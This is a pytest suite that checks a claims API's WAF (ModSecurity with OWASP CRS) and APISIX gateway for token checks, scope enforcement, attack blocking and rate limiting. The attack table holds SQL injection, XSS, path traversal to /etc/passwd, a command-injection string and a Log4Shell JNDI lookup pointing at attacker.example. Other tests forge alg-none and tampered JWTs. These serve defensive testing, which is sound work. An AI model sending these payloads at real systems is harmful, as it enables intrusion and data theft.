"""End-to-end tests through the WAF (ModSecurity + OWASP CRS 4.30.0) and APISIX 3.20.0 with real Keycloak tokens.

Run with: pytest -m gateway   (needs db, keycloak, api, apisix, waf running)
Each check looks at the HTTP response AND the database and/or the ModSecurity audit log (read-only mount).
Attack requests carry a unique `t=` marker so their audit entries can be found. All data is synthetic.
"""
from __future__ import annotations

import datetime
import json
import os
import time
import uuid

import httpx
import pytest

from tests.keycloak_support import PROVIDER_SCOPES, b64, claims, get_token, get_token_with_secret, header, temporary_client

pytestmark = [pytest.mark.gateway, pytest.mark.db]
WAF = os.environ.get("WAF_URL", "http://waf:8080")
AUDIT = "/waf-audit/audit.json"
CLAIMS, PROVIDERS = "/api/v1/claims", "/api/v1/providers"


def claim_body(**kw) -> dict:
    body = {"payor_code": "PAYOR-SYN-001", "member_number": "SYN-MEM-000777",
            "service_date": (datetime.date.today() - datetime.timedelta(days=3)).isoformat(),
            "diagnosis_codes": ["J06.9", "E11.9"], "total_amount": "18250.50", "currency": "KES"}
    body.update(kw)
    return body


def provider_body(n: int) -> dict:
    return {"name": "Synthetic Gateway Clinic", "provider_type": "CLINIC", "registration_number": f"SYN-REG-0006{n:02d}",
            "county": "Kiambu", "contact_email": "gateway.clinic@example.net"}


def marker() -> str:
    return uuid.uuid4().hex[:12]


def audit_entries(mark: str, wait: float = 3.0) -> list[dict]:
    """ModSecurity audit entries whose request URI contains the marker (the log is written asynchronously)."""
    deadline = time.monotonic() + wait
    while True:
        found = []
        if os.path.exists(AUDIT):
            with open(AUDIT, errors="ignore") as fh:
                for line in fh:
                    if mark in line:
                        try:
                            found.append(json.loads(line)["transaction"])
                        except (ValueError, KeyError):
                            pass
        if found or time.monotonic() > deadline:
            return found
        time.sleep(0.3)


def rule_ids(entries: list[dict]) -> set[str]:
    return {m["details"]["ruleId"] for e in entries for m in e.get("messages", [])}


@pytest.fixture(scope="module")
def tok():
    return {cid: get_token(cid) for cid in ("provider-a", "provider-b", "payor-a", "payor-b")}


@pytest.fixture()
def gw():
    with httpx.Client(base_url=WAF, timeout=15) as client:
        yield client


def auth(token: str, **extra) -> dict:
    return {"Authorization": f"Bearer {token}", **extra}


# ================================================================ legitimate traffic (no false positives)
def test_legitimate_claim_lifecycle_passes_waf_and_gateway(gw, tok, admin_db):
    m = marker()
    created = gw.post(f"{CLAIMS}?t={m}", json=claim_body(), headers=auth(tok["provider-a"]))
    assert created.status_code == 201
    cid = created.json()["id"]
    own = gw.get(f"{CLAIMS}/{cid}?t={m}", headers=auth(tok["provider-a"]))
    payor = gw.get(f"{CLAIMS}/{cid}?t={m}", headers=auth(tok["payor-a"]))
    review = gw.patch(f"{CLAIMS}/{cid}/status?t={m}", json={"status": "UNDER_REVIEW", "reason": "Synthetic review - patient's documents complete (ref 2026/11)"},
                      headers=auth(tok["payor-a"]))
    assert (own.status_code, payor.status_code, review.status_code) == (200, 200, 200)
    assert created.headers.get("X-Request-ID") and "X-RateLimit-Remaining" in created.headers
    assert admin_db.execute("SELECT status, submitted_by FROM claims WHERE id = %s", (cid,)).fetchone() == ("UNDER_REVIEW", "provider-a")
    assert not [e for e in audit_entries(m, wait=1.0) if e.get("is_interrupted")]          # nothing blocked: no false positive


def test_payor_onboarding_through_gateway(gw, tok, admin_db):
    r = gw.post(PROVIDERS, json=provider_body(1), headers=auth(tok["payor-b"]))
    assert r.status_code == 201
    assert admin_db.execute("SELECT registered_by FROM providers WHERE id = %s", (r.json()["id"],)).fetchone() == ("payor-b",)


# ================================================================ authentication and scopes at the gateway
@pytest.mark.parametrize("kind", ["missing", "garbage", "tampered", "alg-none"])
def test_gateway_rejects_bad_tokens_before_the_api(gw, tok, kind):
    real = tok["provider-a"]
    bad = {"missing": None, "garbage": "not.a.jwt",
           "tampered": f"{b64(header(real))}.{b64({**claims(real), 'provider_id': 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb'})}.{real.rsplit('.', 1)[1]}",
           "alg-none": f"{b64({**header(real), 'alg': 'none'})}.{b64(claims(real))}."}[kind]
    r = gw.get(CLAIMS, headers=auth(bad) if bad else {})
    assert r.status_code == 401
    assert "request_id" not in r.text            # the API's JSON error envelope: proves APISIX answered, not the API
    # F-029: the gateway's own 401 is JSON (same shape as the API), not an nginx HTML page.
    assert r.headers["content-type"].startswith("application/json") and r.json() == {"error": "authentication_required"}
    # One Bearer challenge with our realm (no product name). For invalid tokens APISIX appends the standard RFC 6750
    # error and error_description fields (the description reveals the rejection reason: noted in F-029).
    assert r.headers.get("www-authenticate", "").startswith('Bearer realm="claims"')


@pytest.mark.parametrize("who,method,path,body,scope", [
    ("provider-a", "patch", "status", {"status": "APPROVED"}, "claims:adjudicate"),
    ("payor-a", "post", "claims", "claim", "claims:submit"),
    ("provider-b", "post", "providers", "provider", "providers:write"),
])
def test_gateway_enforces_route_scopes_and_nothing_is_written(gw, tok, admin_db, who, method, path, body, scope):
    claim = gw.post(CLAIMS, json=claim_body(), headers=auth(tok["provider-a"])).json()
    url = {"status": f"{CLAIMS}/{claim['id']}/status", "claims": CLAIMS, "providers": PROVIDERS}[path]
    payload = body if isinstance(body, dict) else {"claim": claim_body(), "provider": provider_body(2)}[body]
    before = admin_db.execute("SELECT (SELECT count(*) FROM claims), (SELECT count(*) FROM providers), (SELECT count(*) FROM claim_events)").fetchone()
    r = getattr(gw, method)(url, json=payload, headers=auth(tok[who]))
    assert r.status_code == 403
    assert f"required scopes {scope} not present" in r.text                    # APISIX's scope check
    after = admin_db.execute("SELECT (SELECT count(*) FROM claims), (SELECT count(*) FROM providers), (SELECT count(*) FROM claim_events)").fetchone()
    assert after == before


@pytest.mark.keycloak_admin
def test_gateway_rejects_token_without_audience(gw):
    with temporary_client(org_claim="provider_id", org_value="aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", scopes=PROVIDER_SCOPES, audience=False) as (cid, secret):
        r = gw.get(CLAIMS, headers=auth(get_token_with_secret(cid, secret)))
    assert r.status_code == 403 and "audience" in r.text


# ================================================================ WAF: attack patterns (valid token, so the WAF is what blocks)
ATTACKS = {
    "sqli-query": ("get", "/api/v1/claims?t={m}&q=1%27%20OR%20%271%27%3D%271", None, {}, "942"),
    "sqli-json-body": ("post", "/api/v1/claims?t={m}", {"payor_code": "PAYOR-SYN-001' OR 1=1--", "member_number": "x"}, {}, "942"),
    "xss-query": ("get", "/api/v1/claims?t={m}&n=%3Cscript%3Ealert(1)%3C%2Fscript%3E", None, {}, "941"),
    "path-traversal": ("get", "/api/v1/claims?t={m}&f=..%2F..%2F..%2Fetc%2Fpasswd", None, {}, "930"),
    "command-injection": ("get", "/api/v1/claims?t={m}&c=%3Bcat%20%2Fetc%2Fpasswd", None, {}, "932"),
    "log4shell-header": ("get", "/api/v1/claims?t={m}", None, {"User-Agent": "${jndi:ldap://attacker.example/a}"}, "944"),
    "scanner-user-agent": ("get", "/api/v1/claims?t={m}", None, {"User-Agent": "sqlmap/1.8"}, "913"),
}


@pytest.mark.parametrize("name", list(ATTACKS))
def test_waf_blocks_attack_and_audits_it(gw, tok, admin_db, name):
    method, path, body, extra, family = ATTACKS[name]
    m = marker()
    before = admin_db.execute("SELECT count(*) FROM claims").fetchone()[0]
    kwargs = {"headers": auth(tok["provider-a"], **extra)}
    if body is not None:
        kwargs["json"] = body
    r = getattr(gw, method)(path.format(m=m), **kwargs)
    assert r.status_code == 403
    assert "request_id" not in r.text                          # the WAF answered, not the API
    entries = audit_entries(m)
    assert entries and entries[0]["is_interrupted"] is True
    assert any(rid.startswith(family) for rid in rule_ids(entries)), sorted(rule_ids(entries))
    assert "949110" in rule_ids(entries)                         # blocked by the inbound anomaly score
    assert "headers" not in entries[0]["request"] and "body" not in entries[0]["request"]
    assert admin_db.execute("SELECT count(*) FROM claims").fetchone()[0] == before


def test_oversized_body_is_rejected_by_the_waf(gw, tok, admin_db):
    m = marker()
    r = gw.post(f"{CLAIMS}?t={m}", content=b'{"pad":"' + b"A" * 70_000 + b'"}', headers=auth(tok["provider-a"], **{"Content-Type": "application/json"}))
    # ModSecurity's request-body limit (64 KB, action Reject) is enforced by the nginx connector with 403, not 413.
    assert r.status_code in (403, 413)
    entries = audit_entries(m)
    assert entries and entries[0]["is_interrupted"] is True
    assert admin_db.execute("SELECT count(*) FROM claims").fetchone()[0] == 0


def test_malformed_json_never_reaches_the_database(gw, tok, admin_db):
    m = marker()
    r = gw.post(f"{CLAIMS}?t={m}", content=b'{"payor_code": "PAYOR-SYN-001", ', headers=auth(tok["provider-a"], **{"Content-Type": "application/json"}))
    assert r.status_code in (400, 403, 422)                      # WAF body-parse rule or the API's validation, never 5xx
    assert admin_db.execute("SELECT count(*) FROM claims").fetchone()[0] == 0


# ================================================================ exposure and header spoofing
@pytest.mark.parametrize("path", ["/health", "/ready", "/docs", "/openapi.json", "/api/v1/claims/../../openapi.json", "/admin", "/apisix/admin/routes"])
def test_internal_and_unrouted_paths_are_not_exposed(gw, path):
    r = gw.get(path)
    assert r.status_code in (400, 403, 404)


def test_spoofed_identity_headers_cannot_widen_access(gw, tok):
    a_claim = gw.post(CLAIMS, json=claim_body(), headers=auth(tok["provider-a"])).json()
    spoof = auth(tok["provider-b"], **{"X-Provider-Id": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", "X-Userinfo": b64({"provider_id": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa"}),
                                       "X-Payor-Code": "PAYOR-SYN-001", "X-Forwarded-User": "provider-a"})
    r = gw.get(f"{CLAIMS}/{a_claim['id']}", headers=spoof)
    assert r.status_code == 404


# ================================================================ rate limiting (runs last: it exhausts this client's quota)
def test_zz_rate_limit_per_client_ip_cannot_be_bypassed_with_forwarded_headers(gw, tok):
    statuses = []
    for i in range(70):
        spoof = {"X-Forwarded-For": f"203.0.113.{i}", "X-Real-IP": f"198.51.100.{i}"}   # attempts to look like many clients
        r = gw.get(f"{PROVIDERS}?limit=1", headers=auth(tok["payor-a"], **spoof))
        statuses.append(r.status_code)
        if r.status_code == 429:
            assert r.json() == {"error_msg": "rate_limited"}
            break
    assert 429 in statuses and len(statuses) <= 61              # 60/min per real client IP, spoofed headers ignored
    assert all(s == 200 for s in statuses[:-1])
